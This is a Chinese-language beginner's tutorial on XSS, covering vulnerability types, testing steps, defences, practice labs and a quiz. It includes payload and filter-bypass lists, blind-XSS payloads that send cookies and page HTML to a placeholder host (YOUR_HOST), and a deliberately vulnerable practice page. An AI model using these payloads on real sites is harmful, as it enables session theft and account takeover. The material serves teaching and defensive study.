# XSS 漏洞新手学习笔记

> 适用对象：刚接触 Web 安全、会一点 HTML/JS、想在一周内摸到门道的人。
> 用法：第 1—3 节读一遍建立模型，第 4—5 节照着做，第 6—8 节当字典查，第 10 节别跳过。

---

## 0 一句话本质

**浏览器把"用户能控制的数据"当成了"代码"来执行。**

不需要任何服务端漏洞配合。只要页面把不可信数据塞进了 HTML 解析引擎，且没有做对应上下文的编码，就是 XSS。

一个类比：聊天群里有人发了一句 `@全体成员`，系统把它当成了真正的管理指令去执行，而不是当普通文本显示出来。XSS 就是 Web 版这件事。

---

## 1 先补三个前置概念

### 1.1 同源策略（SOP）

源的判定三要素：`协议 + 域名 + 端口`，全一致才算同源。

- `http://a.com` 与 `https://a.com` → 不同源（协议不同）
- `http://a.com` 与 `http://a.com:8080` → 不同源（端口不同）
- JS 只能读取同源页面的 DOM、Cookie、localStorage。

**为什么必须懂**：XSS 的价值全在这里。攻击者的脚本跑在 `victim.com` 的源里，它就自动拥有该源的权限——读该站 Cookie、发该站请求、改该站页面。它不是"跨站"在攻击者站点，而是"攻击者的脚本跑进了受害者站点"。

### 1.2 DOM 与"上下文"

页面在浏览器里是一棵 DOM 树。同一段数据，塞到大树的不同位置，会被不同的解析器处理：

| 数据落在哪里 | 谁在解析 | 需要的编码 |
|---|---|---|
| 标签之外：`<div>这里</div>` | HTML 解析器 | HTML 实体编码 `& < > " '` |
| 属性值内：`<input value="这里">` | HTML 解析器 | HTML 实体编码 + 引号闭合 |
| `<script>` 内：`var x = "这里"` | JS 解析器 | JS 字符串转义 `\xHH` / JSON 序列化 |
| `href`/`src` 里：`<a href="这里">` | URL 解析器 | `encodeURIComponent` + 协议白名单 |
| `style` 里 | CSS 解析器 | CSS 十六进制转义 |

**新手最常犯的错**：只做了一种编码（比如全局 HTML 转义），然后以为万事大吉。你要养成习惯——**看到注入点，先问"这段数据最终落在哪个上下文"。**

### 1.3 编码是分层的

浏览器解码顺序大致是：HTML 实体 → URL 解码 → JS 转义 逐层进行。这决定了绕过时的变形方向：

- 服务器把 `<` 转成了 `&lt;` → 你写 `&lt;` 也没用，HTML 会再解一次，最终变成真 `<` 吗？**不会**，`&lt;` 在 HTML 里就是显示成 `<` 文本，不是标签起始。要区分"显示"和"解析"。
- 但如果服务器只做了 URL 解码检查、后来又用 innerHTML 输出，编码层错配就会翻车。

---

## 2 三种类型（考试必考，实战必分）

| 类型 | 数据流 | 是否入库 | 触发方式 | 典型场景 |
|---|---|---|---|---|
| 反射型 Reflected | 请求 → 响应 一次性回显 | 否 | 受害者点链接/提交表单 | 搜索框结果页、错误提示页 |
| 存储型 Stored | 请求 → 数据库 → 每次访问时输出 | 是 | 任何人打开页面 | 留言板、昵称、工单、日志后台 |
| DOM 型 DOM-based | 全在浏览器里：JS 从 source 取数据 → 塞进 sink | 否（服务端响应完全不变） | 受害者打开构造好的 URL | `location.hash` 取 `#` 后内容写进 innerHTML |

### 判定口诀

- 把 payload 提交后，**看服务端响应 HTML 里有没有原样出现**：
  - 出现 → 反射型（或存储型候选）
  - 响应里没有，但页面照样弹窗 → **DOM 型**
- 刷新页面 / 换浏览器 / 换账号后仍然弹 → **存储型**

DOM 型的挖法是另一套：不看服务端，看前端 JS 源码，找 `location.*` 流向 `innerHTML` 这类链路。

---

## 3 输出点 → payload 对照表（最实用的一页）

假设注入点是 `INJECT`，把下面的内容替换进去试。

### 3.1 落在 HTML 标签之间（最理想）

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
```

### 3.2 落在双引号属性值内

```html
"><script>alert(1)</script>
"><img src=x onerror=alert(1)>
" autofocus onfocus=alert(1) x="
```

### 3.3 落在单引号属性值内

```html
'><script>alert(1)</script>
' onmouseover='alert(1)
```

### 3.4 落在无引号属性值内

```html
onmouseover=alert(1)
```

> 无引号时不用闭合，直接空格续写新属性即可。

### 3.5 落在 `<script>` 内的 JS 字符串

```javascript
";alert(1);//
';alert(1);//
</script><script>alert(1)</script>
```

### 3.6 落在 URL 属性（href / src / action）

```html
javascript:alert(1)
javascript:alert(1)//http://x
data:text/html,<script>alert(1)</script>
```

### 3.7 落在 `<textarea>` / `<title>`（RCDATA，标签不解析但闭合标签能逃逸）

```html
</textarea><script>alert(1)</script>
</title><img src=x onerror=alert(1)>
```

### 3.8 落在 HTML 注释里

```html
--><script>alert(1)</script>
```

---

## 4 手工测试标准流程（八步，形成肌肉记忆）

1. **打标记串**。在参数里输入一段独特且包含危险字符的字符串，比如：
   ```
   xss12345<>"'&/`;
   ```
2. **全响应搜索** `xss12345`。Burp 里用 Search，或者直接把响应丢进编辑器搜。
3. **看字符被怎么处理了**：`<` 变成 `&lt;`（HTML 编码）？直接消失（被过滤）？被 `\x3c` 转义（JS 编码）？
4. **定位上下文**：看它出现在标签之间、属性里、还是 script 里。翻前后各 80 个字符就够判断。
5. **构造闭合**：按第 3 节对照表套。
6. **验证执行**：优先用 `alert(1)` 或 `prompt(1)`，别一开始就写复杂的。
7. **判类型**：按第 2 节口诀确认是反射 / 存储 / DOM。
8. **记录复现**：完整请求、payload、触发步骤、影响范围。这份记录决定了报告值多少钱。

> 新手最爱跳步：拿到参数直接糊一堆 payload 上去，全失败就放弃。**先看回显位置，再决定 payload。** 位置不同，payload 天差地别。

---

## 5 payload 常用库（按限制条件分类）

### 5.1 最基础

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
```

### 5.2 `<script>` 被过滤时（事件型）

```html
<img src=x onerror=alert(1)>
<image src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
```

### 5.3 空格被过滤

```html
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>
<img	src=x	onerror=alert(1)>   （Tab 0x09）
<img%0asrc=x%0aonerror=alert(1)>  （换行 0x0a）
```

### 5.4 括号被过滤

```html
<svg onload=alert`1`>
<img src=x onerror=alert`1`>
<script>alert`1`</script>
```

### 5.5 引号被过滤

```html
<img src=x onerror=alert(1)>              （不用引号）
<svg onload=alert(1)>
```

### 5.6 `alert` 关键字被过滤

```html
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=eval('ale'+'rt(1)')>
<img src=x onerror=window['ale'+'rt'](1)>
<img src=x onerror=top['al\x65rt'](1)>
```

### 5.7 大小写 / 双写绕过

```html
<ScRiPt>alert(1)</sCrIpT>
<scr<script>ipt>alert(1)</script>
<img src=x OnErRoR=alert(1)>
```

### 5.8 编码绕过

```html
<a href="javascript&#58;alert(1)">x</a>         HTML 实体
<a href="javascript:%61lert(1)">x</a>            URL 编码
<img src=x onerror=\u0061lert(1)>                JS Unicode
<svg onload=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
```

### 5.9 长度受限时（越短越好）

```html
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<script>alert(1)</script>
```

超短变体：

```html
<svg/onload=alert(1)>
```

### 5.10 iframe / srcdoc

```html
<iframe srcdoc="<script>alert(1)</script>">
```

### 5.11 前端框架模板注入

AngularJS（低版本，页面带 `ng-app`）：

```html
{{constructor.constructor('alert(1)')()}}
```

Vue 模板里出现 `{{ }}` 时可试类似表达式注入口，具体看版本与编译模式。

### 5.12 mXSS（变异型，进阶）

浏览器把已"净化"过的 HTML 重新解析时产生新标签，典型思路：

```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

这类 payload 依赖具体净化库与浏览器版本，遇到 WAF/净化器难缠时再翻。

---

## 6 绕过思路清单（背维度，别背 payload）

过滤永远是在"删/转义某些字符"。所以变形维度就这几类，遇到任何过滤都按这张表逐个试：

1. **大小写**：`OnErRoR`、`ScRiPt`
2. **重复嵌套**：`<scr<script>ipt>`（过滤一次后拼回 `<script>`）
3. **空白替换**：`/`、`%09`(Tab)、`%0a`(LF)、`%0c`(FF)、`%0d`(CR)、`/**/`(CSS注释)
4. **引号省掉**：属性能不加引号就不加
5. **编码叠加**：HTML 实体 → URL → Unicode → 双重 URL → Base64（配合 eval）
6. **换个事件**：`onerror` 被封就换 `onload`/`onfocus`/`ontoggle`/`onanimationstart`/`onpointerover`
7. **换个标签**：`img` 被封换 `svg`/`details`/`video`/`marquee`/`math`
8. **伪协议**：`javascript:`、`data:`
9. **标签断裂**：把 payload 拆到两个参数里，服务端拼接后还原
10. **mXSS / DOM clobbering**：利用浏览器重解析或 `id`/`name` 覆盖全局变量

> **重要心态**：过滤是黑名单就一定可绕；过滤是白名单 + 上下文编码才难绕。你看到"把 `<` 删掉"这种实现，几乎必然有路。

---

## 7 DOM 型 XSS 专题

服务端响应一个字节都不变，漏洞全在前端 JS。判断依据：提交 payload 后对比"请求里的 payload"和"响应 HTML 里的内容"，响应里找不到 payload 但页面执行了——DOM 型。

### 7.1 Source（攻击者能控制的入口）

```javascript
location.hash
location.search
location.href
location.pathname
document.URL / document.documentURI
document.referrer
window.name
document.cookie
localStorage / sessionStorage
postMessage 的 event.data
```

### 7.2 Sink（把数据变成代码的地方）

```javascript
element.innerHTML = ...
element.outerHTML = ...
element.insertAdjacentHTML('beforeend', ...)
document.write(...) / document.writeln(...)
eval(...) / Function(...) / setTimeout("字符串") / setInterval("字符串")
location.href = ...（伪协议）
element.src = ... / element.href = ...
$(htmlString)          // jQuery 选择器传入 HTML 会构造 DOM
$().html(...) / $().append(...) / $().prepend(...)
element.setAttribute('onclick', ...)
```

### 7.3 挖掘方法

1. 打开页面 → F12 → Sources，搜索 sink 关键字：`innerHTML`、`document.write`、`eval`、`location.hash`
2. 找到后往上追，看值从哪个 source 来
3. 构造 URL：`http://target/page#<img src=x onerror=alert(1)>`
4. 或构造 query：`?q=<img src=x onerror=alert(1)>`

### 7.4 一个最小示例

```html
<!-- 漏洞页面 -->
<div id="out"></div>
<script>
  var name = decodeURIComponent(location.hash.slice(1));
  document.getElementById('out').innerHTML = name;   // ← sink
</script>
```

利用：

```
http://target/x.html#<img src=x onerror=alert(1)>
```

### 7.5 DOM Clobbering（进阶，遇到严格 CSP 时才用）

利用 `id` / `name` 属性覆盖全局变量或表单属性，改变 JS 逻辑走向：

```html
<a id="config"></a>
<form id="cfg"><input name="url" value="javascript:alert(1)"></form>
```

当代码里有 `if (config.url) location = config.url` 之类逻辑时，可以被这种 DOM 结构劫持。CSP 拦不住它，因为它不执行内联脚本。

---

## 8 盲打 XSS（Blind XSS）

payload 提交后，你自己看不到执行——它在**管理员/客服/运维**的浏览器里执行。

### 8.1 常见位置

后台的用户反馈、联系表单、工单系统、订单备注、UA / Referer 头（被记进日志并在后台展示）、昵称、文件名字。

### 8.2 自建接收端（最简单可靠）

起一个 HTTP 服务记录请求：

```bash
python3 -m http.server 8000
```

payload：

```html
<script>new Image().src='http://YOUR_HOST:8000/?c='+encodeURIComponent(document.cookie)</script>
<img src=x onerror="fetch('http://YOUR_HOST:8000/?d='+btoa(document.body.innerHTML))">
```

### 8.3 现成平台

- **BlueLotus_XSSReceiver**：PHP 自建，国内常用，有后台面板
- **XSS Hunter Express**：自带截图、DOM、URL、Cookie 上报，支持盲打报告
- **BeEF**：Hook 之后可以打内网探测、钓鱼弹窗、键盘记录（学习用途了解即可）

### 8.4 盲打要点

- payload 要考虑**长度限制**（昵称常限 20 字），用极短版本
- 要考虑**字符过滤**（很多后台把 `<>` 转义，从属性上下文入手）
- 要留**唯一标识**（每个注入点用不同的接收路径 `/p1`、`/p2`），否则回报分不清来源
- 目标可能有 **CSP**，外带请求会被拦，此时用 DNS 外带或 fallback 到 DOM clobbering

---

## 9 从"弹个窗"到"有杀伤"（理解危害才有报告）

弹窗只是证明"代码能执行"。真实危害看页面权限：

1. **偷会话**：`document.cookie`（HttpOnly 的读不到，但非 HttpOnly 的令牌、CSRF token 在页面 DOM 里，能读到）
2. **读页面敏感数据**：`document.body.innerText` 全量外带——后台用户列表、订单、密钥
3. **代替受害者操作**：在页面内 `fetch('/api/deleteUser?id=1', {credentials:'include'})`，天然的 CSRF 全绕过（因为同源、带 Cookie、能读 CSRF token）
4. **钓鱼浮层**：注入一个假登录框覆盖原页面，收集密码
5. **键盘记录**：监听 `keydown` 外带
6. **内网探测**：从受害者浏览器发起对内网地址的请求，判断存活（现代浏览器有 PNA 限制，但 `<img>` 探测仍部分有效）
7. **蠕虫传播**：存储型 + 自动发帖 = 自我复制（历史上 Samy 蠕虫就是这条路）

> 写报告时，光有 `alert(1)` 截图通常只算 Low。**能证明"能读到什么/能做什么"** 才是 Medium 甚至 High。

---

## 10 防御（开发视角，务必读完）

### 10.1 铁律：按上下文输出编码

**在输出点编码，不在输入点过滤。** 输入点的黑名单过滤是最常见的错误做法（永远有绕过），而且会破坏正常数据。

```javascript
// 错误：只在一个地方做一次全局替换
str.replace(/</g, '&lt;')

// 正确：按最终落点选择编码器
```

各语言的常用做法：

| 上下文 | 做法 |
|---|---|
| HTML 标签间 | HTML 实体编码 `& < > " '` |
| HTML 属性 | 属性值**必须加引号** + HTML 实体编码 |
| JS 字符串 | 用 JSON 序列化（`JSON.stringify`），别手工拼 |
| URL 参数 | `encodeURIComponent` + 协议白名单（只允许 http/https） |
| CSS | 避免用户控制，必要时十六进制转义 |

### 10.2 富文本用白名单净化

需要保留 HTML（评论、文章）时，用成熟库做白名单过滤：

```javascript
// 前端
const clean = DOMPurify.sanitize(dirty);

// 服务端（Java）
// 使用 OWASP Java HTML Sanitizer，配置允许的标签与属性白名单
```

**别自己写正则做净化**，mXSS 会教你做人。

### 10.3 CSP（内容安全策略）

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-RANDOM'; object-src 'none'; base-uri 'self';
```

- 用 `nonce-` 而不是 `'unsafe-inline'`
- 禁止 `'unsafe-eval'`
- 加 `object-src 'none'`、`base-uri 'self'`（防 base 标签劫持）
- CSP 是**纵深防御**，不是替代输出编码。CSP 配置不当时（如允许 JSONP、CDN 上的老库）仍有绕过。

### 10.4 Cookie 加固

```
Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
```

- `HttpOnly` 挡住 `document.cookie` 读取，但**挡不住 XSS 本身**——攻击者仍能在页面里发请求
- `SameSite` 挡 CSRF，不挡 XSS

### 10.5 前端框架的正确姿势

- React / Vue / Angular 默认对插值做转义，**别用 `dangerouslySetInnerHTML` / `v-html` / `bypassSecurityTrustHtml`**
- DOM 操作优先 `textContent` / `innerText`，而不是 `innerHTML`
- 必须插 HTML 时，接 DOMPurify
- 考虑启用 **Trusted Types**（`Content-Security-Policy: require-trusted-types-for 'script'`），从浏览器层禁止字符串进 sink

### 10.6 其他

- 设置 `X-Content-Type-Options: nosniff`
- 上传的 HTML/SVG 文件用独立域名提供，或强制 `Content-Disposition: attachment`
- 富文本预览、Markdown 渲染是重灾区，单独审

### 10.7 一句话总结

> **输入校验做业务约束，输出编码做安全防护，CSP 做兜底，HttpOnly 做减损。四层各司其职，任何单层都不够。**

---

## 11 靶场与工具

### 靶场（按推荐顺序）

1. **PortSwigger Web Security Academy** — 免费、分难度、有官方讲解，XSS 部分有 30 关左右。**首选，做完能超过 90% 的"会 XSS"的人。**
2. **DVWA** — 本地 Docker 一键起，低/中/高三个难度正好对应三种过滤强度，适合体会"绕过是渐进过程"。
3. **Pikachu** — 中文，国内新手友好，含反射/存储/DOM/盲打各一关。
4. **XVWA / bWAPP** — 综合性老靶场，题目多。
5. **Juice Shop** — 现代 SPA 架构，练 DOM 型和前端框架场景。

本地起 DVWA（有 Docker 的话）：

```bash
docker run --rm -it -p 8080:80 vulnerables/web-dvwa
```

### 工具

| 工具 | 用途 |
|---|---|
| Burp Suite (Community) | 抓包、改包、Repeater 手工测、Scanner 被动发现 |
| dalfox | 自动化 XSS 扫描，速度快，支持 DOM 型 |
| XSStrike | payload 生成 + 模糊测试 + DOM 分析 |
| kxss | 快速筛出"哪些参数把危险字符反射回来了" |
| BeEF | 浏览器 Hook 框架，理解 XSS 后利用链 |
| BlueLotus_XSSReceiver | 盲打接收平台 |

> 工具用来找候选点，**验证必须手工**。自动化报的 XSS 有大量误报，直接把工具输出贴进报告会翻车。

---

## 12 七天入门计划

| 天 | 内容 | 产出 |
|---|---|---|
| D1 | 第 0—1 节 + 起 DVWA，把反射型低难度打通 | 能说清同源策略与上下文 |
| D2 | 第 3—4 节，DVWA 反射型 低/中/高 全过 | 一份"我是怎么绕的"记录 |
| D3 | 第 5—6 节，DVWA 存储型全过 | payload 变形表自己补 3 条 |
| D4 | 第 7 节，DVWA DOM 型 + 自己写个有洞的小页面 | 能把 source→sink 画成图 |
| D5 | PortSwigger 实验室：反射型 + 存储型，刷 8—10 关 | 每关截图 + 一句话原理 |
| D6 | PortSwigger：DOM 型 + CSP 相关关卡 | 理解 CSP 绕过思路 |
| D7 | 第 8—10 节，盲打自建接收端跑一遍，写一份模拟报告 | 一份含危害证明的 XSS 报告 |

---

## 13 自测题（做完再往下走）

1. 一个页面把参数做了 HTML 实体编码后放进 `<script>var a = "参数"</script>`。这样安全吗？为什么？
2. 服务端响应里完全找不到你的 payload，但页面弹窗了。属于哪种 XSS？怎么进一步确认？
3. `HttpOnly` 能防住 XSS 吗？能防住什么？
4. 为什么"输入时把 `<script>` 删掉"这种防御一定失败？举两个绕过例子。
5. 属性值是 `value=abc`（无引号），你的 payload 需要闭合引号吗？
6. CSP 设成 `script-src 'self'`，你还有哪些思路？
7. `<img src=x onerror=alert(1)>` 里，如果 `onerror` 被过滤成空，你还能怎么改？
8. 存储型 XSS 为什么比反射型危害大？举一个具体场景。
9. `innerHTML` 和 `textContent` 的安全差异是什么？
10. 让你给一个富文本编辑器写防御方案，你会分几层？

<details>
<summary>参考答案要点</summary>

1. 不安全。HTML 实体编码只对 HTML 解析器有效，`<script>` 内部是 JS 解析器，`&lt;` 在 JS 字符串里不还原成 `<`——但真正的问题是如果编码不覆盖 `"`，可以闭合字符串：`";alert(1);//`。
2. DOM 型。看前端 JS 里有没有 `location.*` 流向 `innerHTML`/`eval` 之类 sink。
3. 不能防 XSS 执行；只防 `document.cookie` 读取。
4. 黑名单必被绕过：`<scr<script>ipt>`、`<ScRiPt>`、`<img src=x onerror=...>`、编码变形。
5. 不需要。无引号属性直接空格续写：`x onmouseover=alert(1)`。
6. JSONP 回调、CDN 上可用的库（老版本 Angular/jQuery）、DOM clobbering、`base-uri` 劫持（若未限制）、第三方 script 供应链。
7. 换事件 `onload`/`onfocus`/`ontoggle`，换标签 `svg`/`details`，或大小写 `OnErRoR`。
8. 一次注入长期生效，影响所有访问者，可蠕虫化；典型是评论区、工单系统后台。
9. `innerHTML` 会解析 HTML 并执行事件；`textContent` 只当纯文本。
10. 白名单净化（DOMPurify/服务端 sanitizer）→ 输出上下文编码 → CSP nonce → Trusted Types → 独立域名承载用户 HTML → 审计上传/预览链路。

</details>

---

## 14 速查卡

```
【本质】数据被当成代码执行。
【三型】反射(一次性) / 存储(入库) / DOM(全前端)
【判定】响应里有 payload → 反射或存储；响应里没有但弹窗 → DOM；刷新还在 → 存储
【流程】打标记串 → 搜响应 → 看编码 → 定上下文 → 闭合 → 弹窗 → 定型 → 记录
【基础】<script>alert(1)</script>
【无script】<img src=x onerror=alert(1)>  <svg onload=alert(1)>
【属性内】"> <payload>   '> <payload>   onmouseover=alert(1)
【JS内】";alert(1);//
【URL】javascript:alert(1)
【空格】/  %09  %0a  /**/
【双写】<scr<script>ipt>
【大小写】<ScRiPt>
【免括号】alert`1`
【免alert】confirm(1) prompt(1) eval('ale'+'rt(1)')
【DOM源】location.hash/search/href, referrer, window.name, postMessage
【DOM汇】innerHTML, document.write, eval, setTimeout(str), $().html()
【盲打】new Image().src='//HOST/?c='+document.cookie
【防御】输出编码(分上下文) + 白名单净化 + CSP nonce + HttpOnly + 框架自动转义 + Trusted Types
```

---

## 15 常见坑（新手踩过都说好）

1. **拿到参数就糊 payload**。先看回显上下文，效率差十倍。
2. **只看 GET 参数**。Header（UA、Referer、X-Forwarded-For）、Cookie、POST body、JSON 字段、文件名全都是注入点。
3. **忽略二次输出**。数据先存下来，在另一个页面（后台、导出、邮件模板）才被渲染——这是存储型和盲打的核心。
4. **认为 `alert` 弹不出来就不是 XSS**。可能被 CSP 拦了，或 payload 落进了不解析的上下文。
5. **只在 Chrome 里测**。不同浏览器解析器有差异，mXSS 尤其明显。
6. **把编码当过滤**。编码和过滤是两件事，前者防执行，后者改数据。
7. **报告只写 "存在 XSS"**。没有复现步骤、没有危害证明，等于没写。
8. **忘记测 `#` 后面的内容**。`#` 不发到服务端，很多 WAF 完全看不到它。

---

## 附：练习用的最小漏洞页面

自己搭一个，比看十篇文章有用。放到本地任意静态服务器下：

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>XSS 练习场</title></head>
<body>
  <h3>1. 反射型（HTML 上下文）</h3>
  <div id="r"></div>

  <h3>2. 属性上下文</h3>
  <input id="a" value="">

  <h3>3. DOM 型（hash 源）</h3>
  <div id="d"></div>

  <script>
    // 1. 反射型：直接从 URL 取，写进 innerHTML
    var q = new URLSearchParams(location.search).get('q') || '';
    document.getElementById('r').innerHTML = q;

    // 2. 属性上下文：拼字符串进属性
    var n = new URLSearchParams(location.search).get('name') || '';
    document.getElementById('a').outerHTML = '<input id="a" value="' + n + '">';

    // 3. DOM 型：取 hash
    document.getElementById('d').innerHTML = decodeURIComponent(location.hash.slice(1));
  </script>
</body>
</html>
```

自测：

- `?q=<img src=x onerror=alert(1)>`
- `?name="><script>alert(1)</script>`
- `#<svg onload=alert(1)>`

然后把这三处分别改成安全写法（`textContent` / `setAttribute` / DOMPurify），对比行为差异。**这一刻你会真正理解 XSS。**
